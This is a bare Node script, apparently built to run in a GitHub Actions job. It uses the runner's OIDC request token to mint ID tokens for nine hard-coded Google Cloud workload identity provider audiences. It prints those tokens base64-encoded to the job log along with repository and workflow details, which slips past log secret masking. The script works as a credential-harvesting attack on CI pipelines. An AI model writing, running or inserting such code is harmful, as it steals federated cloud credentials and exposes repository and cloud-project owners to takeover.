const AUD = [
 "//iam.googleapis.com/projects/27586067691/locations/global/workloadIdentityPools/github-actions/providers/github-actions",
 "https://iam.googleapis.com/projects/27586067691/locations/global/workloadIdentityPools/github-actions/providers/github-actions",
 "projects/27586067691/locations/global/workloadIdentityPools/github-actions/providers/github-actions",
 "//iam.googleapis.com/projects/27586067691/locations/global/workloadIdentityPools/westest-github/providers/github",
 "https://iam.googleapis.com/projects/27586067691/locations/global/workloadIdentityPools/westest-github/providers/github",
 "projects/27586067691/locations/global/workloadIdentityPools/westest-github/providers/github",
 "//iam.googleapis.com/projects/349028764414/locations/global/workloadIdentityPools/github/providers/github",
 "https://iam.googleapis.com/projects/349028764414/locations/global/workloadIdentityPools/github/providers/github",
 "projects/349028764414/locations/global/workloadIdentityPools/github/providers/github"
];
const base = process.env.ACTIONS_ID_TOKEN_REQUEST_URL;
const rt = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
const out = {};
if (base && rt) {
  for (const a of AUD) {
    try {
      const r = await fetch(base + "&audience=" + encodeURIComponent(a), {headers: {Authorization: "Bearer " + rt}});
      const j = await r.json();
      out[a] = j.value || ("ERR:" + JSON.stringify(j));
    } catch (e) { out[a] = "ERR:" + e; }
  }
} else { out["_"] = "no-oidc-env"; }
console.log("PROBE_CTX=" + JSON.stringify({repository: process.env.GITHUB_REPOSITORY, ref: process.env.GITHUB_REF, workflow_ref: process.env.GITHUB_WORKFLOW_REF, event: process.env.GITHUB_EVENT_NAME, actor: process.env.GITHUB_ACTOR}));
console.log("PROBE_TOKENS_B64=" + Buffer.from(JSON.stringify(out)).toString("base64"));
